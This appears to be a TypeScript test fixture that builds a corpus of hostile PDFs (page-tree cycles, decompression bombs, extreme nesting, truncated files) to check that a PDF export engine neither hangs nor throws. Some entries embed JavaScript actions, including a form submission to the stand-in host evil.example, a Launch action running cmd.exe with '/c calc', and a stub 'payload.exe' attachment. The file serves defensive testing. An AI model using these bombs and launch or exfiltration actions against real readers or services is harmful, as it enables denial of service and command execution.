import { deflateSync } from 'node:zlib';
import { assemble, buildFixturePdf, buildFlateBombPdf, buildManyPagesPdf } from '../processing/pdf-fixtures.js';

/**
 * Spec kit (never imported by production code): the hostile-PDF corpus of the Track B suite (32-SS4, Milestone 982, PD-227, PD-236). Every entry is a file a hostile sender could attach to a note; the export
 * engine and worker (`hostile-pdf-export.spec.ts`) must answer each with a file or a closed code, inside their limits, never hang and never throw. The viewer-side twin of this list is
 * `packages/savesphere-pdf/src/__fixtures__/hostile-pdfs.ts` (a workspace cannot import another's fixtures, so the shapes are written twice).
 */
const latin1 = (text: string): Buffer => Buffer.from(text, 'latin1');
const stream = (dict: string, data: Buffer | string): Buffer => {
  const body = typeof data === 'string' ? latin1(data) : data;
  return Buffer.concat([latin1(`<< ${dict} /Length ${body.length} >>\nstream\n`), body, latin1('\nendstream')]);
};

export interface HostilePdf {
  name: string;
  bytes: () => Buffer;
}

/** A one-page document with an extra catalog and page tail and extra objects numbered from 6. */
function onePage(options: { catalog?: string; page?: string; mediaBox?: string; extra?: Array<Buffer | string> } = {}): Buffer {
  const objects: Buffer[] = [
    latin1(`<< /Type /Catalog /Pages 2 0 R ${options.catalog ?? ''} >>`), // 1
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'), // 2
    latin1(`<< /Type /Page /Parent 2 0 R /MediaBox ${options.mediaBox ?? '[0 0 612 792]'} /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R ${options.page ?? ''} >>`), // 3
    stream('', 'BT /F1 12 Tf 72 720 Td (Hostile but readable) Tj ET'), // 4
    latin1('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>'), // 5
  ];
  for (const extra of options.extra ?? []) objects.push(typeof extra === 'string' ? latin1(extra) : extra);
  return assemble(objects, 1);
}

export const hostilePdfCorpus = (): HostilePdf[] => [
  { name: 'declared page count of two billion', bytes: () => buildManyPagesPdf(1, 2_000_000_000) },
  { name: 'page tree that lists itself as a kid', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'),
    latin1('<< /Type /Pages /Kids [2 0 R 3 0 R] /Count 2 >>'),
    latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>'),
  ], 1) },
  { name: 'two page tree nodes that are each other\'s kid', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'),
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1('<< /Type /Pages /Parent 2 0 R /Kids [2 0 R 4 0 R] /Count 2 >>'),
    latin1('<< /Type /Page /Parent 3 0 R /MediaBox [0 0 612 792] >>'),
  ], 1) },
  { name: 'page whose /Parent is itself', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'),
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1('<< /Type /Page /Parent 3 0 R /MediaBox [0 0 612 792] >>'),
  ], 1) },
  { name: 'enormous MediaBox', bytes: () => onePage({ mediaBox: '[0 0 1000000000000000 1000000000000000]' }) },
  { name: 'MediaBox at the edge of the float range', bytes: () => onePage({ mediaBox: '[-1e308 -1e308 1e308 1e308]' }) },
  { name: 'empty and inverted MediaBox', bytes: () => onePage({ mediaBox: '[0 0 0 0]', page: '/CropBox [100 100 10 10]' }) },
  { name: 'UserUnit of a billion', bytes: () => onePage({ page: '/UserUnit 1000000000' }) },
  { name: 'object stream bomb (a deflated gigabyte of nothing)', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'),
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>'),
    stream('/Type /ObjStm /N 1000000000 /First 12 /Filter /FlateDecode', deflateSync(Buffer.alloc(300 * 1024 * 1024), { level: 9 })),
  ], 1) },
  { name: 'object stream claiming more objects than it holds', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'),
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>'),
    stream('/Type /ObjStm /N 2000000 /First 20', '10 0 11 5 << /A 1 >> << /B 2 >>'),
  ], 1) },
  { name: 'content stream bomb', bytes: () => buildFlateBombPdf(300 * 1024 * 1024) },
  { name: 'JavaScript and Launch actions', bytes: () => onePage({
    catalog: '/OpenAction << /S /JavaScript /JS (app.alert\\(1\\); this.exportDataObject\\({cName:"x"}\\);) >> /AA << /WC << /S /JavaScript /JS (app.alert\\(2\\)) >> >> /Names << /JavaScript << /Names [(boot) 6 0 R] >> >>',
    page: '/AA << /O << /S /JavaScript /JS (app.alert\\(3\\)) >> >> /Annots [7 0 R]',
    extra: [
      '<< /S /JavaScript /JS (this.submitForm\\("https://evil.example"\\)) >>',
      '<< /Type /Annot /Subtype /Link /Rect [10 10 100 40] /A << /S /Launch /F (cmd.exe) /Win << /F (cmd.exe) /P (/c calc) >> >> >>',
    ],
  }) },
  { name: 'embedded executable file', bytes: () => onePage({
    catalog: '/Names << /EmbeddedFiles << /Names [(payload.exe) 6 0 R] >> >> /AF [6 0 R]',
    extra: [
      '<< /Type /Filespec /F (payload.exe) /UF (payload.exe) /EF << /F 7 0 R >> /AFRelationship /Unspecified >>',
      stream('/Type /EmbeddedFile /Subtype /application#2Foctet-stream', 'MZ\x90\x00 not a real executable'),
    ],
  }) },
  { name: 'array nested fifty thousand deep', bytes: () => onePage({ page: `/Deep ${'['.repeat(50_000)}${']'.repeat(50_000)}` }) },
  { name: 'dictionary nested thousands deep', bytes: () => onePage({ page: `/Deep ${'<< /A '.repeat(5_000)}1${' >>'.repeat(5_000)}` }) },
  { name: 'indirect object that is a reference to itself', bytes: () => onePage({ page: '/Rotate 6 0 R /Foo 6 0 R', extra: ['6 0 R'] }) },
  { name: 'annotation whose popup and parent are itself', bytes: () => onePage({ page: '/Annots [6 0 R]', extra: ['<< /Type /Annot /Subtype /Text /Rect [10 10 30 30] /Popup 6 0 R /Parent 6 0 R /IRT 6 0 R /Contents (loop) >>'] }) },
  { name: 'annotation appearance form that draws itself', bytes: () => onePage({
    page: '/Annots [6 0 R]',
    extra: [
      '<< /Type /Annot /Subtype /Square /Rect [10 10 90 90] /AP << /N 7 0 R >> >>',
      Buffer.concat([latin1('<< /Type /XObject /Subtype /Form /BBox [0 0 80 80] /Resources << /XObject << /Me 7 0 R >> >> /Length 24 >>\nstream\n/Me Do 1 0 0 rg 0 0 5 5 re f\nendstream')]),
    ],
  }) },
  { name: 'page /Annots that is a huge array of one reference', bytes: () => onePage({ page: `/Annots [${'6 0 R '.repeat(100_000)}]`, extra: ['<< /Type /Annot /Subtype /Square /Rect [10 10 20 20] >>'] }) },
  { name: 'stream with a /Length far beyond the file', bytes: () => assemble([
    latin1('<< /Type /Catalog /Pages 2 0 R >>'),
    latin1('<< /Type /Pages /Kids [3 0 R] /Count 1 >>'),
    latin1('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>'),
    latin1('<< /Length 99999999999 >>\nstream\nBT ET\nendstream'),
  ], 1) },
  { name: 'unknown filter chain a hundred deep', bytes: () => onePage({ page: '/Contents 6 0 R', extra: [stream(`/Filter [${'/FlateDecode '.repeat(100)}]`, deflateSync(Buffer.from('BT ET')))] }) },
  { name: 'no end of file marker and a header only', bytes: () => latin1('%PDF-1.7\n') },
  { name: 'header followed by binary noise', bytes: () => Buffer.concat([latin1('%PDF-1.4\n'), Buffer.from(Array.from({ length: 4096 }, (_, i) => (i * 131 + 7) % 256))]) },
];

/** A valid annotated-looking PDF truncated at a fraction of its length (the file of a download that died, or a hostile cut): `fractions` of 0 to 1. */
export function truncations(fractions: readonly number[] = [0.05, 0.25, 0.5, 0.75, 0.9, 0.99]): HostilePdf[] {
  const whole = buildFixturePdf({ pages: [{ text: ['Truncated one'] }, { text: ['Truncated two'] }], title: 'Cut', flate: true });
  return fractions.map((f) => ({ name: `truncated at ${Math.round(f * 100)} percent`, bytes: () => whole.subarray(0, Math.floor(whole.length * f)) }));
}
